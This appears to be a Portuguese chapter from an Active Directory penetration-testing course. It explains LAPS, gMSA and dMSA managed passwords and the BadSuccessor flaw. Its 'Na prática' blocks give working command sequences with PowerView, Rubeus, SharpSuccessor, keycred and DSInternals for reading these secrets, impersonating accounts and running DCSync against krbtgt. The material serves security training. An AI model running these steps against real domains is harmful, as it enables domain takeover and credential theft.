# 7. Senhas gerenciadas: LAPS, gMSA e dMSA

## O problema das senhas que não mudam

Duas situações antigas davam trabalho aos administradores e alegria aos atacantes:

| Situação | Por que era ruim |
|---|---|
| A conta **Administrator local** tinha a mesma senha em todas as máquinas (vinha da imagem de instalação) | Comprometer uma máquina era comprometer todas |
| **Contas de serviço** eram usuários comuns com senha escolhida por uma pessoa, que nunca era trocada | Senhas fracas, guardadas em vários servidores, quebráveis offline |

A segunda merece uma explicação, porque dá contexto ao resto. Lembre do capítulo [5](kerberos.md): **qualquer usuário pode pedir um ticket para qualquer serviço**, e esse ticket vem cifrado com a chave da conta de serviço. Se a conta tem senha fraca, o atacante pede o ticket, leva para casa e testa senhas até abrir. Esse ataque se chama **Kerberoasting** (capítulo [5](kerberos.md)), e ele só funciona contra senhas que um humano escolheu.

A resposta da Microsoft, nos dois casos, foi a mesma: **tirar a senha das mãos das pessoas**. O AD gera uma senha longa e aleatória, troca periodicamente e entrega só a quem for autorizado.

<figure><img src="../../.gitbook/assets/ad-fig-34.svg" alt="Três soluções para o mesmo problema. Em todas, o privilégio passa a ser &quot;poder obter a senha&quot;"><figcaption><p>Três soluções para o mesmo problema. Em todas, o privilégio passa a ser "poder obter a senha"</p></figcaption></figure>

{% hint style="success" %}
**Em uma frase**

Senhas gerenciadas acabam com o ataque de adivinhar senha, mas criam um alvo novo: **o direito de ler a senha**.
{% endhint %}

## LAPS

O **Windows LAPS** (*Local Administrator Password Solution*) faz cada máquina sortear uma senha para o administrador local, trocá-la periodicamente e guardá-la **no próprio objeto de computador, no AD**.

<figure><img src="../../.gitbook/assets/ad-fig-35.svg" alt="O ciclo do LAPS. A senha de cada máquina é diferente e fica no AD"><figcaption><p>O ciclo do LAPS. A senha de cada máquina é diferente e fica no AD</p></figcaption></figure>

{% code title="Como a senha aparece no objeto do computador" %}
```
distinguishedName             : CN=SRV-FILES,OU=Servidores,DC=br,DC=acme,DC=local
msLAPS-Password               : {"n":"Administrator","t":"1dc8a3f2b4e1c00","p":"7Ia-SkAtMi6+0j"}
                                      n = conta          t = quando foi definida    p = a senha
msLAPS-PasswordExpirationTime : 12/04/2026 09:14:02   ← quando a máquina vai trocá-la
```
{% endcode %}

O que é preciso saber:

- A senha é guardada **em texto claro** (há uma opção de guardar cifrada, em outro atributo). A proteção é a **permissão de leitura** do atributo.
- Por padrão, só Domain Admins leem. O direito é delegado a outros grupos, quase sempre **na OU**, e desce por herança para os computadores dela.
- Existe uma versão antiga, o *Microsoft LAPS*, com outro atributo: `ms-Mcs-AdmPwd`. Ambientes migrados podem ter os dois.

O abuso não tem truque: descobre-se **quem pode ler** o atributo e compromete-se uma dessas contas. A descoberta é enumeração de ACL (capítulo [3](permissoes.md)): procurar ACEs de `ReadProperty` sobre `msLAPS-Password`.

### Na prática: achar onde há LAPS e quem pode ler

São duas perguntas. O **módulo ActiveDirectory**, o módulo PowerShell oficial da Microsoft, mostra em quais computadores o LAPS está ativo: a data de expiração é legível por um usuário comum, ao contrário da senha. O **PowerView**, um script PowerShell de enumeração, percorre as OUs atrás das ACEs de leitura.

```powershell
# computadores com LAPS: os que têm a data de expiração preenchida
Get-ADComputer -Filter * -Properties 'msLAPS-PasswordExpirationTime' | Where-Object { $_.'msLAPS-PasswordExpirationTime' -ne $null } | Select-Object Name, 'msLAPS-PasswordExpirationTime'
# quem recebeu a leitura da senha, OU por OU
Get-DomainOU | Get-DomainObjectAcl -ResolveGUIDs | Where-Object {($_.ObjectAceType -like 'ms-LAPS-Password') -and ($_.ActiveDirectoryRights -match 'ReadProperty')} | ForEach-Object {$_ | Add-Member NoteProperty 'IdentityName' $(Convert-SidToName $_.SecurityIdentifier);$_}
```

{% code title="Uma ACE de leitura do LAPS delegada em uma OU" %}
```
ObjectDN              : OU=Servidores,DC=br,DC=acme,DC=local     ← vale para os computadores desta OU
ActiveDirectoryRights : ReadProperty, ExtendedRight
ObjectAceType         : ms-LAPS-Password
IdentityName          : BR\helpdesk                           ← quem pode ler
```
{% endcode %}

No filtro, o PowerView usa o nome que o atributo tem no schema, `ms-LAPS-Password`, com um hífen a mais. No LAPS antigo, troque por `ms-Mcs-AdmPwd`. O módulo LAPS responde à mesma pergunta para uma OU com `Find-LapsADExtendedRights -Identity <DN da OU>`.

### Na prática: ler a senha e usá-la

Com uma conta que tenha a permissão, a leitura é uma consulta comum. Há três formas equivalentes. A do módulo LAPS (que pode ser copiado de uma máquina para outra) já devolve a conta e a senha em campos separados.

```powershell
Get-LapsADPassword -Identity srv-files -AsPlainText
Get-ADComputer -Identity srv-files -Properties msLAPS-Password | select -ExpandProperty msLAPS-Password
Get-DomainObject -Identity srv-files$ | select -ExpandProperty msLAPS-Password
# a senha é de uma conta LOCAL: o usuário é .\administrator, e o winrs pede a senha em seguida
winrs -r:srv-files -u:.\administrator cmd
```

Se a leitura voltar vazia, a conta usada não tem a permissão sobre aquele computador. Os demais canais de acesso remoto estão no capítulo [14](../o-metodo-do-atacante/acesso-a-maquinas.md).

{% hint style="warning" %}
**Erro comum**

"A senha do LAPS me dá acesso ao domínio." Ela é de uma conta **local**, de **uma** máquina. O valor está no que há dentro daquela máquina. E ela muda: se o acesso parar de funcionar, a senha foi trocada.
{% endhint %}

## gMSA

Uma **gMSA** (*group Managed Service Account*) é uma conta de serviço cuja senha ninguém conhece. São 256 bytes aleatórios, trocados a cada 30 dias, e a conta pode ser usada por vários servidores ao mesmo tempo (por isso "group").

A parte interessante é que a senha **não fica armazenada**. Ela é **calculada** sempre que alguém autorizado a pede:

<figure><img src="../../.gitbook/assets/ad-fig-36.svg" alt="A senha de uma gMSA é uma função de um segredo do domínio e de dados da conta"><figcaption><p>A senha de uma gMSA é uma função de um segredo do domínio e de dados da conta</p></figcaption></figure>

{% code title="Os dois atributos que importam em uma gMSA" %}
```
objectClass                                : msDS-GroupManagedServiceAccount
sAMAccountName                             : svc-relatorios$
msDS-GroupMSAMembership                    : (quem pode obter a senha)
   → mostrado como PrincipalsAllowedToRetrieveManagedPassword
   → exemplo: CN=SRV-WEB,OU=Servidores,...   e   CN=bruno,OU=TI,...
msDS-ManagedPassword                       : (o blob com a senha, calculado na hora da leitura)
```
{% endcode %}

Pontos de atenção:

- **Nem Domain Admins leem a senha por padrão.** Só quem está em `msDS-GroupMSAMembership`.
- Se alguém fora da lista lê o atributo, ele vem **vazio, sem erro**. Isso confunde: parece que deu certo e não deu.
- A senha é binária e não pode ser digitada. O que se faz é derivar dela a **chave AES** (com o salt de conta de máquina) e usar a chave.

O abuso, de novo, é de permissão: achar quem está na lista de autorizados e comprometer essa conta. Depois, a gMSA é só mais uma identidade, e a pergunta volta a ser "onde ela é administradora?".

### Na prática: listar as gMSAs e quem pode obter a senha

Toda gMSA tem a classe `msDS-GroupManagedServiceAccount`, e é por ela que se busca. O módulo ActiveDirectory tem um comando dedicado; o PowerView chega ao mesmo resultado com um filtro LDAP.

```powershell
Get-ADServiceAccount -Filter *
Get-DomainObject -LDAPFilter '(objectClass=msDS-GroupManagedServiceAccount)'
# quem está na lista de autorizados de uma delas
Get-ADServiceAccount -Identity svc-relatorios -Properties * | select PrincipalsAllowedToRetrieveManagedPassword
```

{% code title="Exemplo de saída" %}
```
PrincipalsAllowedToRetrieveManagedPassword
------------------------------------------
{CN=SRV-WEB,OU=Servidores,DC=br,DC=acme,DC=local, CN=bruno,OU=TI,DC=br,DC=acme,DC=local}
```
{% endcode %}

Cada nome dessa lista é um caminho: comprometer o bruno, ou ser administrador do SRV-WEB e agir como a conta da máquina.

### Na prática: extrair a senha e convertê-la em chave

Os comandos rodam em uma sessão com a identidade de quem está na lista. A leitura do blob é do módulo ActiveDirectory. A decodificação e o cálculo da chave são do **DSInternals**, um módulo PowerShell que entende os formatos internos do AD. O **Rubeus**, binário .NET que fala Kerberos, usa a chave no final.

```powershell
# 1. ler o blob (se vier vazio, a conta usada não está na lista)
$Passwordblob = (Get-ADServiceAccount -Identity svc-relatorios -Properties msDS-ManagedPassword).'msDS-ManagedPassword'
# 2. decodificar e derivar a chave AES. O salt é: DOMÍNIO em maiúsculas + "host" + nome.domínio em minúsculas
$decodedpwd = ConvertFrom-ADManagedPasswordBlob $Passwordblob
ConvertTo-KerberosKey -Password $decodedpwd.SecureCurrentPassword -Salt BR.ACME.LOCALhostsvc-relatorios.br.acme.local
# 3. abrir um processo com a identidade da gMSA (prompt elevado)
Rubeus.exe asktgt /user:svc-relatorios /aes256:<chave aes256 calculada> /opsec /force /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

O campo `CurrentPassword` do passo 2 traz a senha em si, mas ela não pode ser digitada; por isso se trabalha com a chave. No processo novo, o passo seguinte é o do capítulo [14](../o-metodo-do-atacante/acesso-a-maquinas.md): descobrir onde a gMSA é administradora.

Existe também a **sMSA** (*standalone*): a mesma ideia, presa a **um único** computador.

## dMSA: a conta que sucede outra

A **dMSA** (*Delegated Managed Service Account*) chegou com o Windows Server 2025. Além de ter senha gerenciada, ela resolve um problema de adoção: migrar um serviço antigo para uma conta gerenciada sem reconfigurar tudo.

A ideia é a **sucessão**: a dMSA é declarada sucessora de uma conta antiga e **passa a ter os privilégios dela**. O serviço troca de conta e continua funcionando.

<figure><img src="../../.gitbook/assets/ad-fig-37.svg" alt="A migração liga as duas contas nos dois sentidos. Depois dela, a dMSA age com os privilégios da antiga"><figcaption><p>A migração liga as duas contas nos dois sentidos. Depois dela, a dMSA age com os privilégios da antiga</p></figcaption></figure>

| Atributo | Fica em | Significado |
|---|---|---|
| `msDS-ManagedAccountPrecededByLink` | Na dMSA | Qual conta ela sucede |
| `msDS-GroupMSAMembership` | Na dMSA | Quem pode obter o material de autenticação dela |
| `msDS-SupersededManagedAccountLink` | Na conta antiga | Qual dMSA a sucedeu |
| `msDS-SupersededServiceAccountState` | Na conta antiga | Estado da migração (`2` = concluída) |

Quando uma dMSA se autentica, o KDC emite um TGT cujo **PAC contém os SIDs e grupos da conta sucedida**. É isso que "herdar os privilégios" significa, tecnicamente.

## BadSuccessor: a falha e a correção

A falha original estava em **em quem o KDC acreditava**:

{% code title="A lógica do KDC ao autenticar uma dMSA: ANTES da correção" %}
```
1. Quem pede está em msDS-GroupMSAMembership da dMSA?
2. Lê msDS-ManagedAccountPrecededByLink da dMSA        # "quem eu sucedo"
3. Monta o PAC com os grupos dessa conta e emite o TGT.

# Problema: tudo o que o KDC consulta está NA dMSA.
# Quem cria a dMSA escreve o que quiser nela, inclusive "eu sucedo um Domain Admin".
```
{% endcode %}

Bastava ter o direito de **criar** uma dMSA em alguma OU (`CreateChild`) para se passar por qualquer conta do domínio. A Microsoft corrigiu o KDC em agosto de 2025:

{% code title="A lógica do KDC: DEPOIS da correção" %}
```
1. Quem pede está em msDS-GroupMSAMembership da dMSA?
2. Lê msDS-ManagedAccountPrecededByLink da dMSA.
3. Vai até a conta apontada e confere:
       msDS-SupersededManagedAccountLink aponta de volta para esta dMSA?
       msDS-SupersededServiceAccountState indica migração concluída?
   não → recusa
4. Monta o PAC com os grupos dessa conta e emite o TGT.
```
{% endcode %}

Agora o vínculo precisa ser **mútuo**. Só que isso não elimina a técnica: transforma-a em um abuso de permissão. Se o atacante tem escrita sobre a conta alvo, **ele mesmo grava os atributos do passo 3**.

<figure><img src="../../.gitbook/assets/ad-fig-38.svg" alt="BadSuccessor depois da correção. São precisos dois direitos, e o resultado é a identidade do alvo"><figcaption><p>BadSuccessor depois da correção. São precisos dois direitos, e o resultado é a identidade do alvo</p></figcaption></figure>

| Requisito | Para quê |
|---|---|
| `CreateChild` em alguma OU | Criar a dMSA. Quem cria é o **dono** e a controla por completo |
| `GenericWrite` (ou mais) sobre a conta alvo | Gravar os dois atributos de vínculo de volta |

O resultado é um TGT da dMSA com o PAC da conta alvo. Se o alvo tem direito de replicação, o atacante faz DCSync.

### Na prática: achar os dois direitos e escolher o alvo

Os dois requisitos são ACEs, então a busca é a de sempre: o `Find-InterestingDomainAcl`, do PowerView, filtrado pela sua conta e pelos grupos dela. Para escolher o alvo, o **SharpADWS**, um binário .NET que consulta o diretório pelo serviço web do AD (ADWS) em vez de LDAP, lista quem tem direito de replicação.

```powershell
# procure CreateChild sobre uma OU e GenericWrite (ou mais) sobre uma conta
Find-InterestingDomainAcl -ResolveGUIDs | ?{$_.IdentityReferenceName -match '<sua conta ou um grupo dela>'}
# contas com direito de replicação: os alvos que mais valem
SharpADWS.exe DCSync -action list
```

### Na prática: executar o BadSuccessor

O **SharpSuccessor** é um binário .NET que cria a dMSA e já grava nela o vínculo "eu sucedo o alvo" e a permissão de uso para a sua conta. O vínculo de volta é gravado com o módulo ActiveDirectory, e o ticket é pedido com o Rubeus. No exemplo, ana tem `CreateChild` na OU Servicos e `GenericWrite` sobre `svc-backup`, uma conta com direito de replicação.

```powershell
# 1. criar a dMSA apontando para o alvo
SharpSuccessor.exe add /impersonate:svc-backup /path:"OU=Servicos,DC=br,DC=acme,DC=local" /account:ana /name:dmsa-ana
# 2. gravar NO ALVO o vínculo de volta e o estado "migração concluída"
Set-ADObject -Identity "CN=svc-backup,OU=Servicos,DC=br,DC=acme,DC=local" -Replace @{'msDS-SupersededManagedAccountLink'='CN=dmsa-ana,OU=Servicos,DC=br,DC=acme,DC=local'}
Set-ADObject -Identity "CN=svc-backup,OU=Servicos,DC=br,DC=acme,DC=local" -Add @{'msDS-SupersededServiceAccountState'=2}
# 3. um TGT da sua conta, gravado em arquivo
Rubeus.exe asktgt /user:ana /aes256:<chave aes256 da ana> /domain:br.acme.local /opsec /force /outfile:ana.tgt
# 4. com ele, pedir o TGT da dMSA, que vem com o PAC do alvo
Rubeus.exe asktgs /targetuser:dmsa-ana$ /service:krbtgt/BR.ACME.LOCAL /opsec /dmsa /nowrap /ptt /ticket:ana.tgt
# 5. usar o direito herdado: replicar uma conta
Get-ADReplAccount -SamAccountName krbtgt -Server dc-br01
```

O `klist` confirma o ticket do passo 4. O passo 5 usa o `Get-ADReplAccount`, do **DSInternals** (módulo PowerShell que entende os formatos internos do AD). Os atributos do passo 2 também podem ser gravados com o PowerView: `Set-DomainObject -Identity svc-backup -Set @{'<atributo>'='<valor>'}`, uma vez para cada atributo.

{% hint style="warning" %}
**Rastro**

O pedido desse ticket tem um formato incomum (um TGT obtido por meio de um TGS-REQ), que sistemas de detecção nos DCs sinalizam. Existe uma variante mais discreta, que obtém antes um TGT legítimo da própria dMSA por meio de Shadow Credentials (capítulo [8](certificados.md)) e só então pede a personificação.
{% endhint %}

### Na prática: a variante discreta, com Shadow Credentials

Parte-se da dMSA já criada e ligada ao alvo (passos 1 e 2 do bloco anterior). O que muda é o pedido do ticket. Primeiro obtém-se um TGT legítimo da própria dMSA, por Shadow Credentials, com o **keycred** (binário apresentado no capítulo [8](certificados.md)). Só então vem a personificação, feita com o `badS4U2self`, um utilitário em Python usado pelo WSL.

```powershell
# 1. quem criou a dMSA é dono dela: dar a si mesmo controle total
Add-DomainObjectAcl -TargetIdentity "CN=dmsa-ana,OU=Servicos,DC=br,DC=acme,DC=local" -PrincipalIdentity "ana" -Rights All
# 2. gravar uma chave pública na dMSA (o keycred salva o .pfx correspondente)
keycred.exe add -u BR.ACME.LOCAL/ana --aes-key <chave aes256 da ana> -t dmsa-ana$ --dc dc-br01.br.acme.local
# 3. incluir a própria dMSA na lista de quem pode usá-la, mantendo a sua conta
Set-ADServiceAccount -Identity "dmsa-ana" -PrincipalsAllowedToRetrieveManagedPassword "ana","dmsa-ana$"
# 4. TGT da dMSA por PKINIT (sai em arquivo .ccache)
keycred.exe auth -u BR.ACME.LOCAL/dmsa-ana$ --pfx dmsa-ana$.pfx --dc dc-br01.br.acme.local
# 5. no WSL: pedir a personificação a partir desse ccache e gravar o ticket em .kirbi
badS4U2self 'kerberos+ccache://br.acme.local\dmsa-ana$:dmsa.ccache@<IP do DC>' 'krbtgt/br.acme.local@br.acme.local' 'dmsa-ana$@br.acme.local' --dmsa --kirbi dmsa.kirbi
# 6. de volta ao Windows: injetar o ticket e seguir como no bloco anterior
Rubeus.exe ptt /ticket:dmsa.kirbi
```

No passo 5, `dmsa.ccache` é o arquivo gerado no passo 4, renomeado para simplificar a linha. São dois os requisitos que o KDC confere aqui: um TGT da dMSA e a presença dela em `msDS-GroupMSAMembership`. Os passos 2 a 4 existem para cumprir os dois.

## Resumo do capítulo

| Recurso | O segredo | Quem pode obtê-lo | Onde está o abuso |
|---|---|---|---|
| **LAPS** | Senha do admin local | Quem tem `ReadProperty` em `msLAPS-Password` | Delegação ampla da leitura |
| **gMSA** | Senha da conta de serviço | Quem está em `msDS-GroupMSAMembership` | Delegação ampla da leitura |
| **dMSA** | Identidade herdada de outra conta | Quem cria a dMSA e escreve na conta alvo | `CreateChild` + `GenericWrite` |
| Todas as gMSAs | KDS root key | Domain Admins | Persistência (capítulo [18](../o-metodo-do-atacante/persistencia-e-dominancia.md)) |

{% hint style="success" %}
**Em uma frase**

Onde havia uma senha fraca para adivinhar, agora há uma permissão para enumerar. O trabalho do atacante mudou de "quebrar" para "descobrir quem pode ler".
{% endhint %}
